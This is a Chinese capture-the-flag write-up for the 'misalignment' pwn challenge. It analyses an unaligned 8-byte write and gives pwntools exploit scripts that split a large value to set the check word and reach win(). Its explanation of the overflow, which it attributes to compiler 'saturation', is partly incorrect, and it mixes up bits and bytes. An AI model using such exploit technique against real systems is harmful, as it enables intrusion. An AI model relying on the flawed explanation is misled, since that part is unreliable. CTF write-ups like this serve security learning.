
# 目录

- [程序基本信息：](#%E7%A8%8B%E5%BA%8F%E5%9F%BA%E6%9C%AC%E4%BF%A1%E6%81%AF)
- [IDA反汇编](#ida%E5%8F%8D%E6%B1%87%E7%BC%96)
- [攻击分析](#%E6%94%BB%E5%87%BB%E5%88%86%E6%9E%90)
- [编写攻击脚本](#%E7%BC%96%E5%86%99%E6%94%BB%E5%87%BB%E8%84%9A%E6%9C%AC)
	- [原因：有符号类型饱和截断 vs. 无符号位模式保留](#%E5%8E%9F%E5%9B%A0%E6%9C%89%E7%AC%A6%E5%8F%B7%E7%B1%BB%E5%9E%8B%E9%A5%B1%E5%92%8C%E6%88%AA%E6%96%AD-vs-%E6%97%A0%E7%AC%A6%E5%8F%B7%E4%BD%8D%E6%A8%A1%E5%BC%8F%E4%BF%9D%E7%95%99)
		- [直接赋值 `s[4] = 0xb5…` 变成 `0x7ff…`](#%E7%9B%B4%E6%8E%A5%E8%B5%8B%E5%80%BC-s4--0xb5-%E5%8F%98%E6%88%90-0x7ff)
		- [拆成两部分相加不变](#%E6%8B%86%E6%88%90%E4%B8%A4%E9%83%A8%E5%88%86%E7%9B%B8%E5%8A%A0%E4%B8%8D%E5%8F%98)
		- [一句话](#%E4%B8%80%E5%8F%A5%E8%AF%9D)
- [最终exp:](#%E6%9C%80%E7%BB%88exp)



> 我去，这道题，第一次靠自己玩这个位操作

# 程序基本信息：

file命令显示是64位的，动态链接，checksec显示保护全开

# IDA反汇编

![Pasted image 20261125130704.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261125130704.png>)

可以发现这个就是让我们篡改这个 &s\[1]+7 的位置，让它等于 0x0b000000b5

# 攻击分析

win函数就是能获取flag的函数，我们只需要想办法让这个 &s\[1] + 7 这个 DWORD 等于 0x0b000000b5就可以了，由于这个位置一开始是被初始化为 0xdeadbeaf的，所以得去修改它

注意这里各个操作的含义

- s\[s\[6]+7] = s\[4]+s\[5] 的意思是，取s\[6] 部位的值+7作为存储的目标位置，然后 4 和 5 就是我们输入的数据，
- &s\[1] + 7的含义就和上面那个不同了，这个意思是取s\[1] 的地址 进行加上 7 位的意思

这里的话我们需要让从 s\[1] 这个数组的地址 偏移 7bit 后 读取的 DWORD 为 0x0b000000b5的话，就不能只是单纯的去输入一个完整的 0x0b000000b5，而应该分开输入

这里举一个例子（因为是小端序，所以用户的输入会被逆序存储）

```
s[1]: 00 00 00 00 | 00 00 00 ef
s[2]: be ad de 00 | 00 00 00 00    ->  这是程序一开始对这部分的初始化值

|
v

s[1]: 00 00 00 00 | 00 00 00 b5
s[2]: 00 00 00 0b | 00 00 00 00  ->  我们要修改成这样
```

只有让这个数组在内存中的数据是这样存储的，才能达到的我们的目的

所以我们先对 s\[1] 进行输入，我们应该输入的值是 0xb500000000000000，因为这是小端序，存储后就能达到我们的目标预期了

然后再对 s\[2] 进行输入：0x000000000b000000

最后程序在做  `if ( *(__int64 *)((char *)&s[1] + 7) == 0xB000000B5LL )`  这个比较的时候，就会从 &s\[1] + 7 的部分向后读DWORD字节，于是就能得到 0xB000000B5了

# 编写攻击脚本

```python
from pwn import *

context.log_level = 'debug'
context.terminal = ['tmux', 'new-window']

p = process('./misalignment')

# gdb.attach(p)
# p=remote('svc.pwnable.xyz',30003)

target = p64(0x0000000B000000B5)

print(target)

part1=0xb5<<56

part2=part1//2
# gdb.attach(p)
p.sendline(str(part1).encode())
# p.sendline(str(part1-part2).encode())
p.sendline(b'0 -6')
p.sendline(str(0x0b<<24).encode())
p.sendline(b'0 -5')

p.sendline(b'0 0 10')

p.interactive()
```

这里原理其实并不复杂，对他们进行移位操作就可以了，不过需要注意的是，这个脚本看似没问题，实际上跑起来却是不能成功通过检测的，

这里通过调试，可以得知，在我们传入 0xb500000000000000 的时候，程序存储进去的 却是 
`0x7fffffffffffffff`，经过和AI的探讨后，应该是这么回事：

> [!IMPORTANT]
> 原因：被截断为有符号整数的最大值
许多编程语言和库在处理超出范围的整数时，会将其“饱和”到该类型的合法极值。
你传入的：0xb500000000000000（十六进制）
对应的十进制：13,037,254,674,726,879,232
\_\_int64 的最大值：0x7FFFFFFFFFFFFFFF = 9,223,372,036,854,775,807
你的数字比 __int64 的最大值还要大约 40%，所以程序无法用有符号 64 位整数来表示它。当它尝试存储时，如果代码没有显式处理溢出，很多运行时环境（如 JSON 解析器、数据库驱动、某些 API 绑定）会选择直接赋值为该类型的最大值，也就是 0x7FFFFFFFFFFFFFFF。
这就解释了为什么你传进去 0xb5...，读出来却变成了 0x7FFF...。

所以我们拆成两部分传递就可以解决这个问题，这个C的机制是这样的：

## 原因：有符号类型饱和截断 vs. 无符号位模式保留

### 直接赋值 `s[4] = 0xb5…` 变成 `0x7ff…`

- `s[4]` 是 `__int64`（**有符号 64 位**），最大值 `0x7FFFFFFFFFFFFFFF`。
- `0xb500000000000000` 超过该最大值，编译器做**饱和处理**，自动截断为 `INT64_MAX`（`0x7FFF…`）。
- 后续 `s[4] + s[5]` 基于已饱和的值计算，结果仍是 `0x7FFF…`。

### 拆成两部分相加不变

- 两部分在 `unsigned __int64`（**无符号 64 位**）域内运算，无符号加法不会饱和，精确得到 `0xb500000000000000`。
- 通过强制转换 `(__int64)` 将完整位模式拷贝给 `s[4]`，**绕过了编译器的饱和保护**。
- 后续加法基于该位模式进行，结果保持不变。

### 一句话

**直接赋值触发了有符号类型的饱和保护；拆开相加在无符号域保留完整位模式，再强制拷贝给有符号变量，绕过了饱和机制。**




# 最终exp:

```python
from pwn import *

context.log_level = 'debug'
context.terminal = ['tmux', 'new-window']

p = process('./misalignment')

# gdb.attach(p)
# p=remote('svc.pwnable.xyz',30003)

target = p64(0x0000000B000000B5)

print(target)

part1=0xb5<<56

part2=part1//2
# gdb.attach(p)
p.sendline(str(part2).encode())
p.sendline(str(part1-part2).encode())
p.sendline(b'0 -6')
p.sendline(str(0x0b<<24).encode())
p.sendline(b'0 -5')

p.sendline(b'0 0 10')

p.interactive()
```